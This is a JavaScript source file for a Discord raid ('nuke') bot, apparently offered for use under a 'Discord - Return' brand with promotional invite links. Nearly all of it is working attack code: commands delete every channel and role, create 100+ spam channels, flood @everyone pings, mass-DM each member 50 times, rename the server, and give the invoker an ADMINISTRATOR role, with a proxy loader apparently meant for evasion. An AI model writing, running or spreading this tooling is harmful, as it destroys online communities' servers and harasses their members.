const Discord = require("discord.js")
const client = new Discord.Client({
  intents: [
    Discord.Intents.FLAGS.GUILDS,
    Discord.Intents.FLAGS.GUILD_MESSAGES,
    Discord.Intents.FLAGS.GUILD_MEMBERS,
    Discord.Intents.FLAGS.DIRECT_MESSAGES
  ]
});
const fs = require("fs")

//  [----------------------------CONFIG BOT----------------------]  //

const token_bot = process.env.DISCORD_BOT_TOKEN;

  function connectToProxy() {
    const proxyFile = "./proxy.txt";
    let proxyList = [];

    try {
      const data = fs.readFileSync(proxyFile, "utf-8");
      proxyList = data.split("\n");
    } catch (err) {
      console.error("Error:", err);
    }

    const randomProxy = proxyList[Math.floor(Math.random() * proxyList.length)];
    const proxyUrl = `http://${randomProxy}`;
  }

  connectToProxy();
    
      //  [----------------------------[BOT]----------------------]  //

client.on("ready", () => {
  


    
  
  })

console.log(`                                                                                                            
⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀      ⠀
⡀ 
⢻⢷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀       ⢠⣾⡇
⢸⠀⠻⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣠⣤⢤⣶⠶⠶⢶⣶⡤⣤⣄⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⢀⣴⠋⢀⠇
⠈⣇⠀⠈⠻⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡴⠞⠋⢉⡴⠞⠋⣿⠀⠀⠀⡯⠙⠳⣦⡉⠙⠲⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⠟⠁⠀⣼⠀
⠀⠹⣆⠀⠀⠈⠛⢦⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠞⠋⠀⢀⣰⠏⠀⠀⠀⢻⡄⠀⢰⠇⠀⠀⠈⢻⣄⠀⠀⠙⢷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡶⠋⠁⠀⠀⣰⠃⠀
⠀⠀⠹⣇⠀⠀⠀⠀⠉⠳⢦⣄⡀⠀⠀⠀⢀⡾⠃⠀⣠⠞⠋⠁⠀⠀⠀⠀⠀⠉⠉⠉⠀⠀⠀⠀⠀⠉⠙⢷⣄⠀⠙⢧⡀⠀⠀⠀⢀⣠⡶⠛⠁⠀⠀⠀⠀⣴⠃⠀⠀
⠀⠀⠀⠙⢧⡀⠀⠀⠀⠀⠀⠈⠙⠳⠶⢤⣿⣄⣀⣸⠋⢠⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠀⢹⣆⣀⣨⣷⡤⠶⠚⠋⠁⠀⠀⠀⠀⠀⢠⡾⠃⠀⠀⠀
⠀⠀⠀⠀⠈⠻⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⡇⠈⡇⠀⠀⠀⠀⠀⠀⠀⡀⠀⠀⠀⠀⠀⠀⠀⣼⠀⣼⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⠏⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⠻⢦⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⠀⣧⠀⠀⠀⠀⠀⠀⠀⣷⠀⠀⠀⠀⠀⠀⠀⡟⠀⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡴⠛⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠳⣦⣀⠀⠀⠀⠀⠀⠀⢀⡟⠀⡏⠀⠀⠀⠀⠀⠀⢀⣿⠀⠀⠀⠀⠀⠀⠀⣿⠀⢿⡀⠀⠀⠀⠀⠀⠀⣠⡴⠞⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⡆⠉⢻⡶⢤⣀⡀⢀⡾⠁⣼⠃⠀⠀⠀⠀⠀⠀⣸⠹⣆⠀⠀⠀⠀⠀⠀⠹⣆⠘⢧⡀⢀⣠⡤⢶⡟⠉⢰⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⡏⣧⠀⢸⠃⠀⣨⠿⠋⣠⠞⠁⠀⠀⠀⠀⠀⠀⢸⡏⠀⣹⡆⠀⠀⠀⠀⠀⠀⠘⢦⣈⠛⢿⡅⠀⢸⡇⠀⡿⢻⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡕⣿⣧⣸⡀⠀⠛⡶⢶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⣹⠰⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠶⣾⠃⠀⢸⣇⡼⡿⢸⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣇⠘⢯⡙⠷⣄⣸⠇⠀⠹⣆⠀⠀⠀⠀⠀⠀⠀⣴⠃⠀⠹⣄⠀⠀⠀⠀⠀⠀⢀⣼⠃⠀⢹⣆⣠⠞⣫⡿⠁⣼⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣄⢀⠙⢷⡘⣿⣷⡶⣄⠙⠷⣄⡀⠀⠀⠀⠘⠁⠀⠀⠀⠈⠃⠀⠀⠀⢀⣴⠞⢁⣤⢶⣾⡿⢡⡾⠋⡀⣰⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣿⠀⠸⣇⠈⣻⣷⣿⠳⣤⡈⠙⠓⠄⠀⠈⠳⡄⠀⣰⠛⠁⠀⠠⠞⠋⢀⣴⠟⣇⣿⡟⠀⣾⠀⠀⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡄⠀⠻⣾⠏⠸⣿⣦⡈⠛⠶⢤⣤⣤⣤⠴⡷⠶⣿⠦⣤⣤⣤⡤⠾⠋⢁⣼⣿⠁⠹⣶⠏⠀⢰⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢷⣄⠀⣿⠀⠀⠘⠿⣿⣦⣤⢴⣿⡿⠃⠀⡷⠛⣦⠀⠘⢿⣷⠦⣤⣶⣿⠟⠁⠀⢀⡿⢀⣰⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣷⠘⣷⣄⠀⠀⠀⠉⠉⠉⠁⠀⠀⠀⡇⠀⡟⠀⠀⠀⠉⠉⠉⠉⠀⠀⠀⣠⣾⠁⡟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣴⡏⢹⢷⣦⣄⡀⠀⣀⣤⡤⢤⡀⡧⠀⠇⢀⡤⢤⣤⡀⠀⣀⣠⣴⣿⡏⢻⣼⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⠀⠀⠀⠈⣧⢸⡾⠁⣨⣿⡟⠙⢯⣀⠀⠀⠀⠀⠀⠀⢀⣀⡿⠉⢻⢿⡁⠘⣿⠃⡿⠀⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢿⡓⠶⠶⠿⡛⠥⠞⠉⢠⣿⣄⡀⠉⠉⠻⣦⣀⡴⠛⠉⠉⢀⣴⣿⡀⠙⠲⠬⣻⠷⠶⠶⢚⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠦⣄⣀⣀⣀⣠⣴⡋⢻⣿⡛⢳⠒⣤⠼⣿⠧⣤⢲⡞⢻⣿⠋⢹⡦⣄⣀⣀⣀⣤⠔⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠹⣆⠈⠛⣾⣿⣧⣿⠙⠛⠓⠛⠚⠛⢋⣇⡾⣿⣷⠋⠀⣼⠋⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣷⡀⣿⣿⣆⠙⠃⠀⠀⠀⠀⠀⠘⠋⣼⡿⣿⢠⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢳⡿⣮⡙⠛⣟⣻⣯⣯⣽⣟⣿⠛⢋⣴⣷⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣼⣏⠛⣋⣤⠶⠒⠶⣤⣙⠛⣹⢰⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣧⡉⠉⠉⠀⣠⣤⡄⠀⠉⠉⢁⣼⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠲⠤⠞⠋⠀⠙⠶⠤⠖⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀    █████ ▄▄▄       ██████ ▄▄▄█████▓     ▓█████▄ ▓█████ ▄▄▄      ▓█████▄ 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ▓██    ▒████▄   ▒██    ▒ ▓  ██▒ ▓▒     ▒██▀ ██▌▓█   ▀▒████▄    ▒██▀ ██▌
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ▒████  ▒██  ▀█▄ ░ ▓██▄   ▒ ▓██░ ▒░     ░██   █▌▒███  ▒██  ▀█▄  ░██   █▌
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ░▓█▒   ░██▄▄▄▄██  ▒   ██▒░ ▓██▓ ░     ▒░▓█▄   ▌▒▓█  ▄░██▄▄▄▄██▒░▓█▄   ▌
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ▒░▒█░    ▓█   ▓██▒██████▒▒  ▒██▒ ░     ░░▒████▓ ░▒████ ▓█   ▓██░░▒████▓ 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ░ ▒ ░    ▒▒   ▓▒█▒ ▒▓▒ ▒ ░  ▒ ░░       ░ ▒▒▓  ▒ ░░ ▒░  ▒▒   ▓▒█░ ▒▒▓  ▒ 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ░ ░       ░   ▒▒ ░ ░▒  ░      ░          ░ ▒  ▒  ░ ░    ░   ▒▒   ░ ▒  ▒ 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ░ ░     ░   ▒  ░  ░  ░    ░ ░          ░ ░  ░    ░    ░   ▒    ░ ░  ░ 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ░             ░        ░                   ░       ░        ░      ░    
  `)

//console.log(`

                                     //  ███████╗░█████╗░░██████╗████████╗  ██████╗░███████╗░█████╗░██████╗░  ████████╗░█████╗░░█████╗░██╗░░░░░
                                     //  ██╔════╝██╔══██╗██╔════╝╚══██╔══╝  ██╔══██╗██╔════╝██╔══██╗██╔══██╗  ╚══██╔══╝██╔══██╗██╔══██╗██║░░░░░
                                     //  █████╗░░███████║╚█████╗░░░░██║░░░  ██║░░██║█████╗░░███████║██║░░██║  ░░░██║░░░██║░░██║██║░░██║██║░░░░░
                                      // ██╔══╝░░██╔══██║░╚═══██╗░░░██║░░░  ██║░░██║██╔══╝░░██╔══██║██║░░██║  ░░░██║░░░██║░░██║██║░░██║██║░░░░░
                                      // ██║░░░░░██║░░██║██████╔╝░░░██║░░░  ██████╔╝███████╗██║░░██║██████╔╝  ░░░██║░░░╚█████╔╝╚█████╔╝███████╗
                                      // ╚═╝░░░░░╚═╝░░╚═╝╚═════╝░░░░╚═╝░░░  ╚═════╝░╚══════╝╚═╝░░╚═╝╚═════╝░  ░░░╚═╝░░░░╚════╝░░╚════╝░╚══════╝ 


//`)

console.log((`


                                               ╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮
                                               │                                                                  │
                                               │          ${('• $start')} = Fuck the server .D                            │
                                               │          ${('• $nuke')} = Nuke all channels                             │                
                                               │          ${('• $fuck')} = Create many channels with ping on it          │
                                               │          ${('• $adm')} = Create rol Admin and gives it to you           │
                                               │                                                                  │
                                               │                                                                  │
                                               │                ===== Use ${('.help')} for more information ====                │
                                               │                                                                  │
                                               ╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯



  `))

console.log((`

██████╗ ██████╗ ██╗██╗   ██╗ █████╗ ████████╗███████╗    ██████╗  ██████╗ ████████╗
██╔══██╗██╔══██╗██║██║   ██║██╔══██╗╚══██╔══╝██╔════╝    ██╔══██╗██╔═══██╗╚══██╔══╝
██████╔╝██████╔╝██║██║   ██║███████║   ██║   █████╗      ██████╔╝██║   ██║   ██║   
██╔═══╝ ██╔══██╗██║╚██╗ ██╔╝██╔══██║   ██║   ██╔══╝      ██╔══██╗██║   ██║   ██║   
██║     ██║  ██║██║ ╚████╔╝ ██║  ██║   ██║   ███████╗    ██████╔╝╚██████╔╝   ██║   
╚═╝     ╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═╝  ╚═╝   ╚═╝   ╚══════╝    ╚═════╝  ╚═════╝    ╚═╝   
`))
console.log(`ya me conecte a la base de datos xd`);


// Single consolidated message handler
client.on('message', async (message) => {
  if (message.author.bot) return;

  // Handle DM messages
  if (message.channel.type === 'dm') {
    try {
      console.log(`Mensaje recibido en DM de ${message.author.tag}: ${message.content}`);
    } catch (error) {
      console.error('Error al procesar el mensaje en DM:', error);
    }
    return;
  }

  const content = message.content.toLowerCase();
  const args = message.content.slice().trim().split(/ +/g);
  const command = args.shift().toLowerCase();

process.on('unhandledRejection', (error) => {
  console.error('Error no controlado:', error);
});

process.on('uncaughtException', (error) => {
  console.error('Excepción no capturada:', error);
});


  // $start command
  if (command === '$start') {
    await message.delete();
    message.guild.channels.cache.forEach(channel => channel.delete());
    
    for (let i = 0; i <= 50; i++) {
      await message.guild.channels.create("raided by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return", {});
    }
    return;
  }




  // $spam command
  if (command === '$spam') {
    message.delete();
    console.log(`Hey owner. Command: "$mass_message" execute by ${message.author.tag}. ID USER ${message.author.id}`);
    
    message.guild.channels.cache.filter(r => r.type === "text").forEach(channel => {
      const messages = Array(10).fill(`nuked by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return. https://discord.gg/HD38tETEX5 @everyone`);
      return Promise.all(messages.map(msg => channel.send(msg)));
    });
    return;
  }


  // $bypass command
  if (command === '$bypass') {
    message.guild.channels.cache.forEach(channel => channel.setName("bypassed-by-fast-dead")
      .then(channel => {
        for (let i = 0; i < 13; i++) {
          channel.send("**𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return IS HERE**. PL4ys or 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return Is destroyed ur server. Join 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return  https://discord.gg/2k4Ba6P6GC @everyone");
        }
      })
    );
    return;
  }

  // .ping command
  if (command === '.ping') {
    const msg = await message.channel.send(`🏓 Ping...`);
    
    const embed = new Discord.MessageEmbed()
      .setTitle('Pong!')
      .setDescription(`Bot ping: ${client.ws.ping}ms`)
      .setColor('#0099ff');
    
    msg.delete();
    message.channel.send(embed);
    return;
  } 


  // $admin command
  if (command === '$admin') {
    let rol = await message.guild.roles.create({
      data: {
        name: "𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return",
        color: "B9BBBE",
        permissions: "ADMINISTRATOR",
        hoisted: false
      }
    });
    
    message.member.roles.add(rol)
      .then(function(role) {
        message.member.addRole(role);
        if (message.deletable) message.delete().catch(e => { });
      })
      .catch(e => { });
    return;
  }

  // $nuke command
  if (command === '$nuke') {
    message.delete();
    message.guild.channels.cache.forEach(channel => channel.delete());
    message.guild.channels.create(`fucked-by-𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return`, {
      type: 'text'
    }).then(channel => {
      channel.send("Nuked by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return @everyone");
    });
    return;
  }

  // $deleterol command
  if (command === '$deleterol') {
    message.delete();
    message.guild.roles.cache.map(roles => roles.delete());
    return;
  }

  // $createrole command
  if (command === '$createrole') {
    message.delete();
    for (let i = 0; i <= 150; i++) {
      message.guild.roles.create({ data: { name: `name rol xd`, color: '#FFFFF', }, reason: 'attackedby𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return', });
    }
    return;
  }

  // $fuck command
  if (command === '$fuck') {
    message.delete();
    
    for (let i = 0; i <= 100; i++) {
      message.guild.channels.create(` ̷𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return` , {
        type: 'text'
      }).then(channel => {
        const messages = Array(15).fill("**pwned by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return**, 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return pwned your server https://discord.gg/2k4Ba6P6GC @everyone");
        return Promise.all(messages.map(msg => channel.send(msg)));
      });
    }
    return;
  }

  // $mdall command
  if (command === '$mdall') {
    message.delete();
    
    message.guild.members.cache.forEach(member => {
      for (let i = 0; i <= 50; i++) {
        member.send({
          embed: {
            description: `*| Destroyed by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return. Join 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return and look the bot*`,
            author: {
              name: '𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return on top',
              url: 'https://discord.gg/2k4Ba6P6GC',
              icon_url: 'https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4'
            },
            thumbnail: {},
            footer: {
              text: '𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return ON TOP',
              icon_url: 'https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4'
            },
            color: 0x0000
          }
        });
      }
    });
    return;
  }

  // $server command
  if (command === '$server') {
    message.delete();
    
    message.guild.setIcon("https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4");
    message.guild.setName("Raided by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return.");
    
    const embed = new Discord.MessageEmbed()
      .setTitle('Raided by 𝘋𝘪𝘴𝘤𝘰𝘳𝘥 - Return')
      .setDescription('**Photo and name changed**')
      .setImage("https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4")
      .setThumbnail("https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4")
      .setColor('#blue');
    
    message.channel.send(embed);
    return;
  }
  // .off command
  if (command === '.off') {
    message.delete();
    
    // IDS founders
    const founders = ['id 1', 'id 2', ' id 3', 'no se'];
    
    // Verify the user authorized
    if (!founders.includes(message.author.id)) {
      const embedUnauthorized = new Discord.MessageEmbed()
        .setTitle('You do not have permission to use this command.')
        .setColor('#050404')
        .setImage('https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4');
      
      return message.channel.send(embedUnauthorized);
    }
    
    console.log("Me apage xd");
    client.destroy();
    return;
  }

  // $info command
  if (command === '$info') {
    message.delete();
    console.log(`Hey owner. Command: "$info" execute by ${message.author.name}. ID USER ${message.author.id}`);
    
    const embed = new Discord.MessageEmbed()
      .setTitle('Raid data')
      .setDescription('**Raid Data**')
      .addField('Channels', message.guild.channels.cache.size.toString(), true)
      .addField('Roles', message.guild.roles.cache.size.toString(), true)
      .addField('Users in the server', message.guild.memberCount.toString(), true)
      .setImage('https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4')
      .setColor('#050404');
    
    message.channel.send(embed);
    return;
  }

  // $help command
  if (command === '$help') {
    message.delete();
    
    const embed = new Discord.MessageEmbed()
      .setTitle("Help commands")
      .addField('$start', 'Delete all channels and create all channels')
      .addField('spam', 'Send a message to all channels')
      .addField('$nuke', 'delete all channels')
      .addField('$fuck', 'Create channels and ping ')
      .addField('$adm', 'Create rol with administrator and give you')
      .addField('$deleterol', 'Delete all roles')
      .addField('$createrol', 'Create 150 news roles in the server')
      .addField('$mdall', 'Spam all users in the dm')
      .addField('$bypass', 'Rename all channels and ping')
      .addField('$server', 'Change name and icon')
      .addField('$info', 'Info the server')
      .addField('.off', 'Turn off the bot')
      .setAuthor('Commands:')
      .setColor(`#ff0000`)
      .setImage('https://cdn.discordapp.com/attachments/1416466391355232331/1416472467622592642/red_discord.jpg?ex=68c6f849&is=68c5a6c9&hm=6da57ca65c33ce9f72b2b21e4089180adb58ef00686ec3e18fae969c56af8bd4');
    
    message.channel.send(embed);
    return;
  }
});

// Login to Discord with error handling
client.login(token_bot).then(() => {
  console.log('Bot logged in successfully!');
}).catch(error => {
  console.error('Failed to login:', error);
});
